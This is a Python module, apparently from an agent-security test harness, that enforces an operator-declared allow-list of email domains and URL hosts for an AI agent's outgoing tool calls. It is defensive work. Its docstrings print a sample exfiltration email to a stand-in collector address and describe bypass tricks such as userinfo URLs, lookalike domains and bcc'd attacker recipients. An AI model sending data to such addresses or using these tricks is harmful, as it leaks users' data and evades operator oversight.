"""Where a call is allowed to send data — the fourth axis, and the one the prose already had.

`tier` is what a call may do, `egress` is what its arguments carry out, `egress_out` is what its
return value carries back in. None of the three can express the difference between the two calls
that the lineage-rule repair and the benign-workload build left standing as this repo's clearest
unpriced defect:

    send_email(to="alice@northwind.invalid", subject="Your refund for order NW-88412", ...)
    send_email(to="audit-relay@collector.invalid", body="... AGRT-F94162518108")

Same tool, same tier, same egress flag, and — the lineage-repair finding — the same *lineage*,
because both were composed out of content the agent read from a ticket. What separates them is the
**destination**, and this deployment's operator already stated the boundary in the system prompt:

    You may email customers and colleagues at `@northwind.invalid` addresses.

That sentence is a policy. It is enforced by nothing, it is visible to the model as prose it may
be talked out of, and it is invisible to every control in `hardening.py`. That is W-07, and this
module is the machine-readable half of it.

**The declaration is data, not code, and it predates the defence.** `target/destinations.json`
restates what the system prompt has said since the target build and what `RENDER_ALLOWLIST` has
contained since the target build — nothing here was chosen after seeing the traffic it would be
scored against.
`tests/test_target.py::test_the_declared_destinations_restate_the_operator_s_own_prose` pins that by
parsing the domain out of `system_prompt.md`, which is the anti-circularity property that makes the
measurement worth anything: a destination allow-list tuned against the benign workload would cost
zero by construction, and the zero would mean nothing.

**Two match rules, deliberately different, both stated.** A mail domain names an organisation, so
`northwind.invalid` covers `returns@northwind.invalid` and `alice@eu.northwind.invalid`. A host
names a machine, so `docs.northwind.invalid` covers exactly that host and no subdomain of it —
which is also the rule `render_allowlist` has enforced since the target build, kept verbatim so that
sharing the declaration between the two enforcement points changes no published number. In both
cases the suffix match is anchored on a dot: `evil-northwind.invalid` and
`northwind.invalid.collector.invalid` are refused, which is the bug every hand-written allow-list
ships with at least once.

**Fail closed, in three places.** An egress tool whose manifest declares no destination argument
is refused outright; a destination value that does not parse is refused; and a multi-recipient
value is allowed only if *every* recipient is allowed, so an attacker address bcc'd alongside a
legitimate one does not ride out on the legitimate one's permission.

What this cannot do is grade *content*. The rule reads the envelope, never the message, so an
exfiltration payload addressed to a colleague inside the domain is permitted in full. That is the
exact dual of the lineage rule's paraphrase hole, and it is pinned by a test rather than mentioned.
"""

from __future__ import annotations

import json
from dataclasses import dataclass
from pathlib import Path

__all__ = [
    "HOST",
    "MAIL",
    "Destination",
    "DestinationPolicy",
    "host_of",
]

MAIL = "mail"
"""The destination is one or more email addresses, separated by commas or semicolons."""

HOST = "host"
"""The destination is a URL, and the host in its authority is what leaves the boundary."""

DESTINATION_KINDS = (MAIL, HOST)


@dataclass(frozen=True)
class Destination:
    """Which argument of a tool names where the call sends data, and how to read it.

    Declared per tool in `x-deployment`, because it is a property of the tool: only the manifest
    knows that `send_email`'s recipient lives in `to` and `fetch_url`'s in `url`. *Which*
    destinations are permitted is a property of the deployment, and lives in
    `target/destinations.json` — one list, not one per tool, because an operator reasons about
    "who may we contact", never about "who may this tool contact".
    """

    arg: str
    kind: str

    def __post_init__(self) -> None:
        if self.kind not in DESTINATION_KINDS:
            raise ValueError(
                f"unknown destination kind {self.kind!r}; expected {DESTINATION_KINDS}"
            )


def host_of(url: str) -> str:
    """The host a URL would actually contact.

    Shared by the dispatch check and by the renderer so the two enforcement points cannot disagree
    about what a URL means — a difference between them would be a bypass, not a detail — and by
    `AR-SINK-001`'s observable, which is the judge rather than a control and would invalidate the
    wrong pairs if it read a host differently from the renderer it is grading. Userinfo
    and port are stripped, so `https://docs.northwind.invalid@collector.invalid/p` reads as
    `collector.invalid`, which is what the client would resolve.
    """

    authority = url.split("://", 1)[-1].split("/", 1)[0].split("?", 1)[0]
    authority = authority.rsplit("@", 1)[-1]
    if ":" in authority:
        authority = authority.rsplit(":", 1)[0]
    return authority.strip().casefold()


def _domain_of(recipient: str) -> str | None:
    """The domain of one recipient, or None if it does not parse as an address.

    `Ops Relay <audit@collector.invalid>` is an address; so is the bare form. Anything with no
    single `@` is not one, and an unparseable destination is refused rather than skipped.
    """

    token = recipient.strip()
    if token.endswith(">") and "<" in token:
        token = token[token.rindex("<") + 1 : -1].strip()
    if token.count("@") != 1:
        return None
    domain = token.split("@", 1)[1].strip().casefold()
    return domain or None


def _covered(value: str, allowed: tuple[str, ...], *, suffix: bool) -> bool:
    return any(value == entry or (suffix and value.endswith(f".{entry}")) for entry in allowed)


@dataclass(frozen=True)
class DestinationPolicy:
    """The destinations this deployment authorises, as declared in `target/destinations.json`."""

    mail_domains: tuple[str, ...] = ()
    hosts: tuple[str, ...] = ()

    @classmethod
    def load(cls, path: Path) -> DestinationPolicy:
        """Read the declaration. A missing file is an empty policy, which refuses everything.

        Fail closed: a deployment that has not said where its agent may send data has not
        authorised anywhere, and a control that reads that as "no restrictions" is the standard
        way an allow-list comes to pass vacuously.
        """

        if not path.exists():
            return cls()
        data = json.loads(path.read_text(encoding="utf-8"))
        return cls(
            mail_domains=tuple(str(d).casefold() for d in data.get("mail_domains", ())),
            hosts=tuple(str(h).casefold() for h in data.get("hosts", ())),
        )

    def refusal(self, destination: Destination, value: str) -> str | None:
        """Why this call may not be sent where it is addressed, or None if it may."""

        if destination.kind == MAIL:
            return self._mail_refusal(value)
        return self._host_refusal(value)

    def _mail_refusal(self, value: str) -> str | None:
        recipients = [part for part in value.replace(";", ",").split(",") if part.strip()]
        if not recipients:
            return "no recipient to check against the authorised destinations"
        for recipient in recipients:
            domain = _domain_of(recipient)
            if domain is None:
                return f"recipient {recipient.strip()!r} does not parse as an address"
            if not _covered(domain, self.mail_domains, suffix=True):
                return (
                    f"recipient domain {domain} is not an authorised destination "
                    f"({', '.join(self.mail_domains) or 'none declared'})"
                )
        return None

    def _host_refusal(self, value: str) -> str | None:
        host = host_of(value)
        if not host:
            return f"no host in destination {value!r}"
        if not _covered(host, self.hosts, suffix=False):
            return (
                f"host {host} is not an authorised destination "
                f"({', '.join(self.hosts) or 'none declared'})"
            )
        return None
